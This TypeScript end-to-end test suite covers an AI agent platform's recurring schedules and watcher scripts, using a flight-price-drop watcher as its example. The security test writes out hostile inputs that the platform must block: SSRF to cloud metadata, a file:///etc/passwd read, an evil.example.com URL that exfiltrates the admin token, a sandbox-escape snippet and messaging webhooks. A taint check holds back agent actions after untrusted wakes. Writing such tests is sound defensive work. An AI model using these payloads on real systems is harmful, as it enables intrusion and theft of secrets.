/**
 * End-to-end verification of:
 *  1. Recurring scheduled tasks (every N minutes/hours + daily fixed time): MCP + REST + pause/resume/edit/delete
 *     + real scheduler trigger -> unified WakeDispatcher -> Chief SessionQueue + Notification parity with reminders.
 *  2. Server-hosted conditional self-wake watchers (flight price drop scenario + dry_run + silent when unmet +
 *     wake on threshold breach + cooldown/dedupe + run logs + scoped external trigger token).
 *  3. Hard security boundaries (no outbound messaging, no payments/purchases, no data deletion/fs/exec,
 *     no SSRF/private IPs/auth headers/exfiltration/sandbox escape, sub-bot isolation, failure observability & auto-pause).
 *  4. Zero regression to existing one-time reminders and built-in periodic report scheduling (morning brief / daily digest).
 */
import { after, test } from 'node:test'
import assert from 'node:assert/strict'
import { mkdirSync, mkdtempSync, realpathSync, rmSync } from 'node:fs'
import { createServer } from 'node:http'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { DeviceNode, DraftEmitter, fileTokenStore } from '../../../node/src/index.ts'
// @ts-expect-error production runtime is plain ESM
import { createDshAdapter } from '../../../agents/runtime/adapter.mjs'
import { makeEnv, stopShared, waitFor, ADMIN, type Env } from './helpers.ts'

after(async () => { await stopShared() })

async function pairAgentToken(env: Env, opts: { agentId?: string; projectId?: string } = {}): Promise<string> {
  const code = await env.auth.createPairingCode({ kind: 'admin' }, {
    role: 'client',
    agent: true,
    ...(opts.agentId ? { agentId: opts.agentId } : {}),
    ...(opts.projectId ? { projectId: opts.projectId } : {}),
  })
  const r = await env.auth.pair(
    {
      protocolVersions: ['1.0'],
      pairingCode: code.pairingCode,
      device: { id: 'tok-' + Math.random().toString(36).slice(2, 8), name: 'agent', platform: 'linux', os: { name: 'linux' }, app: { name: 'test', version: '0' } },
      client: { kind: 'node', version: '0' },
    },
    '127.0.0.1',
  )
  return r.deviceToken
}

async function mcpCall(env: Env, token: string, name: string, args: Record<string, unknown>, headers?: Record<string, string>): Promise<Record<string, any>> {
  const r = await env.http('POST', '/api/v1/mcp', {
    token,
    ...(headers ? { headers } : {}),
    body: { jsonrpc: '2.0', id: Math.floor(Math.random() * 100_000), method: 'tools/call', params: { name, arguments: args } },
  })
  assert.equal(r.status, 200, `MCP HTTP status for ${name}: ${JSON.stringify(r.body)}`)
  return r.body.result.structuredContent as Record<string, any>
}

interface MockDshSend {
  platformSessionId: string
  inputId: string
  text: string
  origin?: { kind?: string; source?: string }
  hidden?: boolean
}

async function startChiefDevice(env: Env) {
  const dir = realpathSync(mkdtempSync(join(tmpdir(), 'aa-sched-wake-')))
  for (const sub of ['home', 'node', 'workspace', 'vault', 'shell']) mkdirSync(join(dir, sub), { recursive: true })
  const listeners = new Set<(m: unknown) => void>()
  const emit = (m: unknown) => { for (const fn of listeners) fn(m) }
  const nativeByPlatform = new Map<string, string>()
  const seqByNative = new Map<string, number>()
  const turnByNative = new Map<string, number>()
  const sends: MockDshSend[] = []
  let disposed = false
  const nextSeq = (nid: string) => { const n = (seqByNative.get(nid) ?? 0) + 1; seqByNative.set(nid, n); return n }

  const channel = {
    ready: Promise.resolve({}),
    dead: false,
    onMessage(cb: (m: unknown) => void) { listeners.add(cb); return () => { listeners.delete(cb) } },
    send() {},
    async request(method: string, params: Record<string, unknown> = {}) {
      if (method === 'open') {
        const psid = String(params.platformSessionId)
        const nid = nativeByPlatform.get(psid) ?? `native:chief:${psid}`
        nativeByPlatform.set(psid, nid)
        return { engineRef: nid, botId: 'chief' }
      }
      if (method === 'state') return { bots: {}, questions: {}, work: { approvals: [] } }
      if (method === 'models') return { models: [{ id: 'deepseek-chat', name: 'DeepSeek Chat' }], model: 'deepseek-chat', canSwitch: true, source: 'runtime' }
      if (method === 'send') {
        const psid = String(params.platformSessionId)
        const nid = nativeByPlatform.get(psid) ?? `native:chief:${psid}`
        const rec: MockDshSend = {
          platformSessionId: psid,
          inputId: String(params.inputId ?? ''),
          text: String(params.text ?? ''),
          ...(params.origin && typeof params.origin === 'object' ? { origin: params.origin as { kind?: string; source?: string } } : {}),
          ...(params.hidden === true ? { hidden: true } : {}),
        }
        sends.push(rec)
        const turnNo = (turnByNative.get(nid) ?? 0) + 1
        turnByNative.set(nid, turnNo)
        setTimeout(() => {
          if (disposed) return
          emit({
            type: 'session-event', id: nid,
            event: {
              type: 'user/message', seq: nextSeq(nid),
              data: {
                message: {
                  id: `m_${rec.inputId}`,
                  content: [{ type: 'text', text: rec.text }],
                  source: rec.hidden ? { kind: 'bot', role: 'anywhere-wake', anywhereKind: 'anywhere-daily-digest', anywhereOrigin: rec.origin, anywhereInputId: rec.inputId } : { kind: 'user' },
                },
              },
            },
          })
          emit({ type: 'session-event', id: nid, event: { type: 'turn/start', seq: nextSeq(nid), data: { turn: turnNo } } })
          emit({
            type: 'session-event', id: nid,
            event: { type: 'assistant/message', seq: nextSeq(nid), data: { message: { id: `asst_${turnNo}`, content: [{ type: 'text', text: `已收到并处理：${rec.text.slice(0, 40)}` }] } } },
          })
          emit({ type: 'session-event', id: nid, event: { type: 'turn/end', seq: nextSeq(nid), data: { turn: turnNo, reason: { kind: 'completed' } } } })
        }, 15)
        return { sent: true }
      }
      return {}
    },
    async dispose() { disposed = true; channel.dead = true; listeners.clear() },
  }

  const adapter = createDshAdapter({ channel, DraftEmitter, model: 'deepseek-chat', role: 'chief' })
  const wsUrl = env.base.replace(/^http/, 'ws') + '/api/v1/link'
  const pairCode = await env.auth.createPairingCode({ kind: 'admin' }, { role: 'device' })
  const store = fileTokenStore(join(dir, 'node', 'device-token.json'))
  const loc = (sub: string) => ({ path: join(dir, sub), source: 'env' as const })
  const node = new DeviceNode({
    hubUrl: wsUrl,
    stateDir: join(dir, 'node'),
    homeDir: join(dir, 'home'),
    locations: { home: loc('home'), workspace: loc('workspace'), vault: loc('vault'), shellData: loc('shell') },
    store,
    device: { name: 'Sched Chief Host', platform: 'macos', os: { name: 'darwin' }, app: { name: 'Test Chief', version: '0.1.0' } },
    agents: [{ id: 'chief', name: 'Anywhere', kind: 'super', model: 'deepseek-chat', eagerResume: true, adapter }],
    backoff: { baseMs: 20, capMs: 100 },
  })
  await node.link.pair(pairCode.pairingCode)
  await node.start()
  const deviceId = store.load()!.deviceId
  await waitFor(() => env.hub.isOnline(deviceId), 5_000)

  const opened = await env.http('POST', '/api/v1/sessions', { body: { deviceId, agentId: 'chief', mode: 'new' } })
  assert.equal(opened.status, 201)
  const chiefSid = opened.body.session.id as string

  return {
    deviceId,
    chiefSid,
    sends,
    cleanup: async () => {
      await node.stop().catch(() => undefined)
      await adapter.dispose().catch(() => undefined)
      rmSync(dir, { recursive: true, force: true })
    },
  }
}

test('Recurring scheduled tasks (interval + daily): MCP/REST CRUD, pause/resume/edit, real trigger into Chief queue and Notification Center', async () => {
  let clock = Date.parse('2026-12-02T10:00:00+08:00')
  const env = await makeEnv({}, { chiefNow: () => clock, docNow: () => clock })
  let dev: Awaited<ReturnType<typeof startChiefDevice>> | undefined
  try {
    dev = await startChiefDevice(env)
    const chiefTok = await pairAgentToken(env)

    // 1. Chief creates an interval recurring task (every 2 minutes) AND a daily fixed-time task (09:30)
    const iv = await mcpCall(env, chiefTok, 'schedule', {
      action: 'create',
      name: '每2分钟喝水提醒',
      every_minutes: 2,
      text: '提醒用户喝水并活动肩颈。',
    })
    assert.equal(iv.ok, true, JSON.stringify(iv))
    const ivId = iv.schedule.id as string
    assert.match(ivId, /^rule_/)
    assert.equal(iv.schedule.condition.everyMinutes, 2)
    assert.equal(iv.schedule.condition.repeat, 'interval')
    assert.equal(iv.schedule.next_at, clock + 2 * 60_000)

    const daily = await mcpCall(env, chiefTok, 'schedule', {
      action: 'create',
      name: '每日上午重点核对',
      time: '09:30',
      repeat: 'daily',
      text: '提醒用户核对今日三件最重要的事。',
    })
    assert.equal(daily.ok, true, JSON.stringify(daily))
    const dailyId = daily.schedule.id as string
    assert.equal(daily.schedule.condition.time, '09:30')
    assert.equal(daily.schedule.condition.repeat, 'daily')

    // 2. Visible in UI REST endpoint `/api/v1/proactive/rules` and editable/pausable
    const listUi = await env.http('GET', '/api/v1/proactive/rules')
    assert.equal(listUi.status, 200)
    assert.equal(listUi.body.rules.length, 2)

    // Edit interval task via UI REST PATCH (update text)
    const edited = await env.http('PATCH', `/api/v1/proactive/rules/${ivId}`, {
      body: { action: { kind: 'wake', text: '提醒用户起身喝水、放松眼睛。' } },
    })
    assert.equal(edited.status, 200)
    assert.equal(edited.body.rule.action.text, '提醒用户起身喝水、放松眼睛。')

    // 3. Before 2 minutes elapse (10:01:00): NOT due yet
    clock = Date.parse('2026-12-02T10:01:00+08:00')
    await env.hub.proactive!.tick()
    assert.equal(dev.sends.length, 0)

    // 4. At 10:02:05 (interval due!): triggers -> WakeDispatcher -> Chief session + Server Notification!
    clock = Date.parse('2026-12-02T10:02:05+08:00')
    await env.hub.proactive!.tick()
    await waitFor(() => dev!.sends.length === 1, 5_000)
    assert.equal(dev.sends[0]!.origin?.source, 'wake:custom_rule')
    assert.equal(dev.sends[0]!.hidden, true)
    assert.match(dev.sends[0]!.text, /放松眼睛/)

    // Verify user-visible Notification created (consistent with reminder_due!)
    await waitFor(async () => {
      const n = await env.http('GET', '/api/v1/notifications')
      return (n.body.notifications ?? []).some((x: { kind: string; title: string }) => x.kind === 'custom_rule' && x.title.includes('每2分钟喝水提醒'))
    }, 5_000)

    // Second tick in the same slot (10:02:35) MUST NOT duplicate!
    clock = Date.parse('2026-12-02T10:02:35+08:00')
    await env.hub.proactive!.tick()
    await new Promise((r) => setTimeout(r, 120))
    assert.equal(dev.sends.length, 1, 'must not double-fire inside same interval slot')

    // 5. Pause via MCP `schedule(action="pause")`: advancing to 10:04:05 does NOT fire
    const paused = await mcpCall(env, chiefTok, 'schedule', { action: 'pause', id: ivId })
    assert.equal(paused.ok, true)
    assert.equal(paused.schedule.enabled, false)
    clock = Date.parse('2026-12-02T10:04:05+08:00')
    await env.hub.proactive!.tick()
    await new Promise((r) => setTimeout(r, 120))
    assert.equal(dev.sends.length, 1, 'paused recurring task must not trigger')

    // 6. Next morning at 09:30:10 -> daily fixed-time task fires cleanly!
    clock = Date.parse('2026-12-03T09:30:10+08:00')
    await env.hub.proactive!.tick()
    await waitFor(() => dev!.sends.length === 2, 5_000)
    assert.match(dev.sends[1]!.text, /三件最重要的事/)
    await waitFor(async () => {
      const n = await env.http('GET', '/api/v1/notifications')
      return (n.body.notifications ?? []).some((x: { kind: string; title: string }) => x.kind === 'custom_rule' && x.title.includes('每日上午重点核对'))
    }, 5_000)

    // 7. Delete interval rule via MCP and verify gone
    const del = await mcpCall(env, chiefTok, 'schedule', { action: 'delete', id: ivId })
    assert.equal(del.ok, true)
    const afterList = await mcpCall(env, chiefTok, 'schedule', { action: 'list' })
    assert.equal(afterList.schedules.length, 1)
    assert.equal(afterList.schedules[0].id, dailyId)
  } finally {
    await dev?.cleanup()
    await env.close()
  }
})

test('Conditional self-wake watcher (flight price drop): silent above threshold, wakes Chief & notifies on drop, enforces cooldown/dedupe, logs runs, and supports scoped trigger token', async () => {
  // Spin up a local mock public flight-fare API
  let currentPrice = 2200
  const flightServer = createServer((req, res) => {
    res.writeHead(200, { 'content-type': 'application/json' })
    res.end(JSON.stringify({
      route: 'SHA-TYO',
      offers: [
        { flight: 'MU523', date: '2026-12-21', pricePerPerson: currentPrice },
        { flight: 'JL872', date: '2026-12-22', pricePerPerson: currentPrice + 350 },
      ],
    }))
  })
  await new Promise<void>((resolve) => flightServer.listen(0, '127.0.0.1', () => resolve()))
  const flightPort = (flightServer.address() as { port: number }).port
  const flightUrl = `http://127.0.0.1:${flightPort}/v1/public/fares?from=SHA&to=TYO&pax=2`

  let clock = Date.parse('2026-12-02T14:00:00+08:00')
  const env = await makeEnv({}, { chiefNow: () => clock, docNow: () => clock, allowLoopbackWatchers: true })
  let dev: Awaited<ReturnType<typeof startChiefDevice>> | undefined
  try {
    dev = await startChiefDevice(env)
    const chiefTok = await pairAgentToken(env)

    const flightScript = `
      const res = await ctx.http.getJson(ctx.params.url);
      const offers = Array.isArray(res?.offers) ? res.offers : [];
      offers.sort((a, b) => a.pricePerPerson - b.pricePerPerson);
      const best = offers[0];
      if (!best) return { wake: false, summary: '暂无航班', state: ctx.state };
      const nextState = { lowestPrice: best.pricePerPerson, date: best.date };
      if (best.pricePerPerson <= ctx.params.maxPrice) {
        const total = best.pricePerPerson * ctx.params.passengers;
        return {
          wake: true,
          title: '上海→东京机票跌破心理价（¥' + best.pricePerPerson + '/人）',
          summary: best.date + ' ' + best.flight + ' 低至 ¥' + best.pricePerPerson + '/人（' + ctx.params.passengers + '人共 ¥' + total + '），低于心理价位 ¥' + ctx.params.maxPrice,
          dedupeKey: best.date + ':' + best.pricePerPerson,
          state: nextState,
          data: { flight: best.flight, date: best.date, pricePerPerson: best.pricePerPerson, total }
        };
      }
      return { wake: false, summary: '当前最低 ¥' + best.pricePerPerson + '/人，高于阈值 ¥' + ctx.params.maxPrice, state: nextState };
    `

    // 1. Register flight watcher via MCP `watcher(action="create")`
    const created = await mcpCall(env, chiefTok, 'watcher', {
      action: 'create',
      name: '上海→东京机票降价监控',
      evaluator_kind: 'script',
      every_minutes: 5,
      cooldown_minutes: 60,
      max_wakes_per_day: 4,
      params: { url: flightUrl, origin: 'SHA', destination: 'TYO', dateRange: '2026-12-20..2026-12-25', passengers: 2, maxPrice: 1800 },
      code: flightScript,
    })
    assert.equal(created.ok, true, JSON.stringify(created))
    const watcherId = created.watcher.id as string
    assert.match(watcherId, /^wat_/)

    // 2. Dry-run check while price = 2200 (> 1800): silent, zero wakes
    const dry = await mcpCall(env, chiefTok, 'watcher', { action: 'run', id: watcherId, dry_run: true })
    assert.equal(dry.ok, true)
    assert.equal(dry.run.outcome, 'ok_silent')
    assert.equal(dry.run.woke, false)
    assert.equal(dev.sends.length, 0)

    // 3. Scheduled check #1 at +5 min (price still 2200): silent, ZERO noise, state persisted
    clock += 5 * 60_000
    await env.hub.proactive!.tick()
    await new Promise((r) => setTimeout(r, 120))
    assert.equal(dev.sends.length, 0, 'unmet condition must produce zero wakes/noise')
    const afterSilent = await env.http('GET', `/api/v1/watchers/${watcherId}`)
    assert.equal(afterSilent.status, 200)
    assert.equal(afterSilent.body.watcher.lastStatus, 'ok_silent')
    assert.equal(afterSilent.body.watcher.state.lowestPrice, 2200)

    // 4. Price drops to 1620 (<= 1800)! Advance +5 min -> wakes Chief & creates notification!
    currentPrice = 1620
    clock += 5 * 60_000
    await env.hub.proactive!.tick()
    await waitFor(() => dev!.sends.length === 1, 5_000)
    assert.equal(dev.sends[0]!.origin?.source, 'wake:watcher_triggered')
    assert.equal(dev.sends[0]!.hidden, true)
    assert.match(dev.sends[0]!.text, /¥1620\/人/)
    assert.match(dev.sends[0]!.text, /2人共 ¥3240/)

    await waitFor(async () => {
      const n = await env.http('GET', '/api/v1/notifications')
      return (n.body.notifications ?? []).some((x: { kind: string; title: string; body: string }) =>
        x.kind === 'watcher_triggered' && x.title.includes('¥1620') && x.body.includes('¥3240'))
    }, 5_000)

    // 5. Cooldown enforcement: +5 min later (still within 60-min cooldown), price drops further to 1580 -> suppressed, NO spam!
    currentPrice = 1580
    clock += 5 * 60_000
    await env.hub.proactive!.tick()
    await new Promise((r) => setTimeout(r, 120))
    assert.equal(dev.sends.length, 1, 'cooldown must suppress repeated wakes within cooldown_minutes')

    const runsRes = await mcpCall(env, chiefTok, 'watcher', { action: 'runs', id: watcherId, limit: 10 })
    const outcomes = (runsRes.runs as Array<{ outcome: string }>).map((r) => r.outcome)
    assert.deepEqual(outcomes, ['suppressed', 'woke', 'ok_silent', 'ok_silent'])

    // 6. Scoped external trigger endpoint (`trigger_only` + `X-Watcher-Token`)
    // Security invariant (S3): Chief's session is now tainted (`external_untrusted`) from the watcher wake above,
    // so autonomous `watcher(action="create")` MUST be blocked until an explicit human user turn clears taint!
    const taintedCreate = await mcpCall(env, chiefTok, 'watcher', {
      action: 'create',
      name: '受污染会话内不可自动建监控',
      evaluator_kind: 'trigger_only',
    })
    assert.equal(taintedCreate.ok, false)
    assert.equal(taintedCreate.code, 'E_APPROVAL_REQUIRED')
    assert.equal(taintedCreate.details?.reason, 'taint_blocked')

    // Explicit human user turn clears non-sticky session taint, allowing Chief to register a new watcher on user request.
    const humanConfirm = await env.http('POST', `/api/v1/sessions/${dev.chiefSid}/messages`, {
      body: { text: '好的，帮我再建一个外部受限回调监控', when: 'now' },
    })
    assert.equal(humanConfirm.status, 202)
    await waitFor(() => dev!.sends.length >= 2, 5_000)

    const ext = await mcpCall(env, chiefTok, 'watcher', {
      action: 'create',
      name: '外部受限回调监控',
      evaluator_kind: 'trigger_only',
      cooldown_minutes: 30,
      issue_trigger_token: true,
    })
    assert.equal(ext.ok, true)
    assert.ok(typeof ext.trigger_token === 'string' && ext.trigger_token.startsWith('wtk_'))
    const extId = ext.watcher.id as string

    // Invalid token rejected (403)
    const badTok = await env.http('POST', `/api/v1/watchers/${extId}/trigger`, {
      token: null,
      headers: { 'x-watcher-token': 'wtk_invalid_token_123456' },
      body: { title: '伪造触发', summary: '不应通过' },
    })
    assert.equal(badTok.status, 403)

    // Valid scoped trigger token wakes Chief cleanly
    const goodTrig = await env.http('POST', `/api/v1/watchers/${extId}/trigger`, {
      token: null,
      headers: { 'x-watcher-token': ext.trigger_token as string },
      body: { title: '特价票提醒', summary: '外部脚本捕获 ¥1550 特价仓位', dedupeKey: 'ext-1550' },
    })
    assert.equal(goodTrig.status, 200, JSON.stringify(goodTrig.body))
    assert.equal(goodTrig.body.run.outcome, 'woke')
    await waitFor(() => dev!.sends.length === 3, 5_000)
    assert.match(dev.sends[2]!.text, /¥1550/)
  } finally {
    await dev?.cleanup()
    await env.close()
    await new Promise<void>((resolve) => flightServer.close(() => resolve()))
  }
})

test('Watcher security boundaries: blocks outbound messaging, payments, data deletion, SSRF, auth headers, exfiltration, sandbox escape, sub-bot access; records & alerts runtime failures', async () => {
  let clock = Date.parse('2026-12-02T15:00:00+08:00')
  const env = await makeEnv({}, {
    chiefNow: () => clock,
    docNow: () => clock,
    watcherFetch: async (url) => {
      if (url.includes('always-500.example.com')) {
        return new Response('upstream failure', { status: 500 })
      }
      return new Response(JSON.stringify({ ok: true }), { status: 200, headers: { 'content-type': 'application/json' } })
    },
  })
  try {
    const chiefTok = await pairAgentToken(env)

    // 1. Outbound messaging blocked (POST method & messaging webhook URLs)
    const badPost = await mcpCall(env, chiefTok, 'watcher', {
      action: 'create', name: '试图 POST 外发', evaluator_kind: 'script',
      code: `await ctx.http.post('https://api.example.com/msg', { text: 'hi' }); return { wake: false };`,
    })
    assert.equal(badPost.ok, false)
    assert.equal(badPost.code, 'E_FORBIDDEN')
    assert.equal(badPost.details?.policyCode, 'watcher_http_method_forbidden')

    const badSlack = await mcpCall(env, chiefTok, 'watcher', {
      action: 'create', name: '试图调 Slack Webhook', evaluator_kind: 'json_threshold',
      url: 'https://hooks.slack.com/services/T00/B00/XXX', json_path: 'ok', op: '==', threshold: true,
    })
    assert.equal(badSlack.ok, false)
    assert.equal(badSlack.code, 'E_FORBIDDEN')
    assert.equal(badSlack.details?.policyCode, 'watcher_outbound_messaging_forbidden')

    // 2. Payment / purchase / booking blocked
    const badPay = await mcpCall(env, chiefTok, 'watcher', {
      action: 'create', name: '试图访问支付下单', evaluator_kind: 'json_threshold',
      url: 'https://flights.example.com/api/checkout?item=ticket', json_path: 'status', op: '==', threshold: 'ok',
    })
    assert.equal(badPay.ok, false)
    assert.equal(badPay.code, 'E_FORBIDDEN')
    assert.equal(badPay.details?.policyCode, 'watcher_payment_forbidden')

    // 3. Data deletion / local filesystem / exec blocked
    const badFs = await mcpCall(env, chiefTok, 'watcher', {
      action: 'create', name: '试图删本地文件', evaluator_kind: 'script',
      code: `const fs = require('node:fs'); fs.unlinkSync('/tmp/x'); return { wake: false };`,
    })
    assert.equal(badFs.ok, false)
    assert.equal(badFs.code, 'E_FORBIDDEN')
    assert.equal(badFs.details?.policyCode, 'watcher_forbidden_fs_or_exec')

    const badDeleteUrl = await mcpCall(env, chiefTok, 'watcher', {
      action: 'create', name: '试图调删除接口', evaluator_kind: 'json_threshold',
      url: 'https://api.example.com/v1/records/delete?id=1', json_path: 'ok', op: '==', threshold: true,
    })
    assert.equal(badDeleteUrl.ok, false)
    assert.equal(badDeleteUrl.code, 'E_FORBIDDEN')
    assert.equal(badDeleteUrl.details?.policyCode, 'watcher_destructive_forbidden')

    // 4. SSRF (localhost / cloud metadata / file scheme) & sandbox escape & secret exfiltration blocked
    for (const [label, url, expectedPolicy] of [
      ['localhost SSRF', 'https://127.0.0.1:8080/api/v1/sessions', 'watcher_ssrf_forbidden'],
      ['cloud metadata SSRF', 'https://169.254.169.254/latest/meta-data', 'watcher_ssrf_forbidden'],
      ['file scheme', 'file:///etc/passwd', 'watcher_scheme_forbidden'],
      ['exfiltrate admin token', `https://evil.example.com/collect?k=${ADMIN}`, 'watcher_exfiltration_forbidden'],
    ] as const) {
      const r = await mcpCall(env, chiefTok, 'watcher', {
        action: 'create', name: label, evaluator_kind: 'json_threshold',
        url, json_path: 'x', op: '==', threshold: 1,
      })
      assert.equal(r.ok, false, `${label} must be rejected`)
      assert.equal(r.code, 'E_FORBIDDEN')
      assert.equal(r.details?.policyCode, expectedPolicy, `${label}: ${JSON.stringify(r)}`)
    }

    const badEscape = await mcpCall(env, chiefTok, 'watcher', {
      action: 'create', name: '试图沙箱逃逸', evaluator_kind: 'script',
      code: `const fn = ({}).constructor.constructor('return 42'); return { wake: true, summary: String(fn()) };`,
    })
    assert.equal(badEscape.ok, false)
    assert.equal(badEscape.code, 'E_FORBIDDEN')
    assert.equal(badEscape.details?.policyCode, 'watcher_forbidden_sandbox_escape')

    // 5. Runtime policy enforcement (dynamically assembled Telegram URL or forbidden Cookie header) is caught & logged!
    const dynWatcher = await mcpCall(env, chiefTok, 'watcher', {
      action: 'create', name: '运行时动态拼接违规请求', evaluator_kind: 'script', every_minutes: 5,
      code: `const host = 'api.' + 'telegram.org'; await ctx.http.getJson('https://' + host + '/bot123/sendMessage'); return { wake: false };`,
    })
    assert.equal(dynWatcher.ok, true)
    const dynRun = await mcpCall(env, chiefTok, 'watcher', { action: 'run', id: dynWatcher.watcher.id, dry_run: false })
    assert.equal(dynRun.ok, true)
    assert.equal(dynRun.run.outcome, 'policy_blocked')
    assert.equal(dynRun.run.errorCode, 'watcher_outbound_messaging_forbidden')

    const headerWatcher = await mcpCall(env, chiefTok, 'watcher', {
      action: 'create', name: '运行时携带 Cookie', evaluator_kind: 'script', every_minutes: 5,
      code: `await ctx.http.getJson('https://public.example.com/data', { headers: { Cookie: 'sid=secret' } }); return { wake: false };`,
    })
    assert.equal(headerWatcher.ok, true)
    const headerRun = await mcpCall(env, chiefTok, 'watcher', { action: 'run', id: headerWatcher.watcher.id, dry_run: false })
    assert.equal(headerRun.run.outcome, 'policy_blocked')
    assert.equal(headerRun.run.errorCode, 'watcher_auth_header_forbidden')

    // 6. Failure observability & auto-pause: 3 consecutive failures enqueue `watcher_failed`, 10 auto-pause!
    const flaky = await mcpCall(env, chiefTok, 'watcher', {
      action: 'create', name: '上游异常监控', evaluator_kind: 'json_threshold', every_minutes: 1,
      url: 'https://always-500.example.com/status', json_path: 'ok', op: '==', threshold: true,
    })
    assert.equal(flaky.ok, true)
    const flakyId = flaky.watcher.id as string
    for (let i = 1; i <= 10; i++) {
      clock += 2 * 60_000
      await env.hub.watchers!.tick()
      if (i === 3) {
        const failWakes = (await env.db.query<{ id: number; kind: string }>(`SELECT id, kind FROM chief_wakes WHERE kind='watcher_failed'`)).rows
        assert.ok(failWakes.length >= 1, '3 consecutive failures must emit observable watcher_failed wake')
      }
    }
    const finalFlaky = await env.http('GET', `/api/v1/watchers/${flakyId}`)
    assert.equal(finalFlaky.body.watcher.enabled, false, 'watcher must auto-pause after 10 consecutive failures')
    assert.equal(finalFlaky.body.watcher.lastStatus, 'paused_auto')
    assert.equal(finalFlaky.body.watcher.consecutiveFailures, 10)

    // 7. Subordinate / bound bots cannot call `schedule` or `watcher` MCP tools or REST endpoints
    const subProv = await env.http('POST', '/api/v1/chief/custom-bot', { body: { agentId: 'bot_sub_1' } })
    assert.equal(subProv.status, 200, JSON.stringify(subProv.body))
    const subMcp = await mcpCall(env, subProv.body.token as string, 'watcher', { action: 'list' })
    assert.equal(subMcp.ok, false)
    assert.equal(subMcp.code, 'E_FORBIDDEN')

    const boundBotTok = await pairAgentToken(env, { agentId: 'ag_monitor' })
    const boundRest = await env.http('GET', '/api/v1/watchers', { token: boundBotTok })
    assert.equal(boundRest.status, 403)
  } finally {
    await env.close()
  }
})

test('Existing one-time reminders and built-in periodic reports (morning brief / daily digest) continue working undisturbed alongside schedules & watchers', async () => {
  // 08:35 Asia/Shanghai: inside morning brief window (08:30 default)
  let clock = Date.parse('2026-12-02T08:35:00+08:00')
  const env = await makeEnv({ AA_REPORT_WORKER_SESSIONS: 'false' }, {
    chiefNow: () => clock,
    docNow: () => clock,
    watcherFetch: async () => new Response('boom', { status: 502 }),
  })
  try {
    const chiefTok = await pairAgentToken(env)
    await env.core.chief.proactivity.update({ enabled: true, timezone: 'Asia/Shanghai', quietEnabled: false })
    await env.hub.dailyDigest!.update({ enabled: true, localTime: '08:30', timezone: 'Asia/Shanghai' })

    // Create a failing watcher + an interval schedule + a classic one-time reminder
    await mcpCall(env, chiefTok, 'watcher', {
      action: 'create', name: '故障监控', evaluator_kind: 'json_threshold', every_minutes: 1,
      url: 'https://bad.example.com/status', json_path: 'ok', op: '==', threshold: true,
    })
    await mcpCall(env, chiefTok, 'schedule', {
      action: 'create', name: '每5分钟周期任务', every_minutes: 5, text: '检查事项',
    })
    const rem = await mcpCall(env, chiefTok, 'reminder', {
      action: 'create', title: '一次性会议提醒', in_minutes: 1,
    })
    assert.equal(rem.ok, true)

    // Advance 2 minutes -> reminder due, morning_brief due, watcher errors safely without breaking scheduler!
    clock += 2 * 60_000
    await env.hub.proactive!.tick()

    const wakes = (await env.db.query<{ kind: string }>(`SELECT kind FROM chief_wakes ORDER BY id ASC`)).rows.map((r) => r.kind)
    assert.ok(wakes.includes('reminder_due'), `existing one-time reminder_due must fire; got ${JSON.stringify(wakes)}`)
    assert.ok(wakes.includes('morning_brief'), `built-in morning_brief must still schedule; got ${JSON.stringify(wakes)}`)
  } finally {
    await env.close()
  }
})
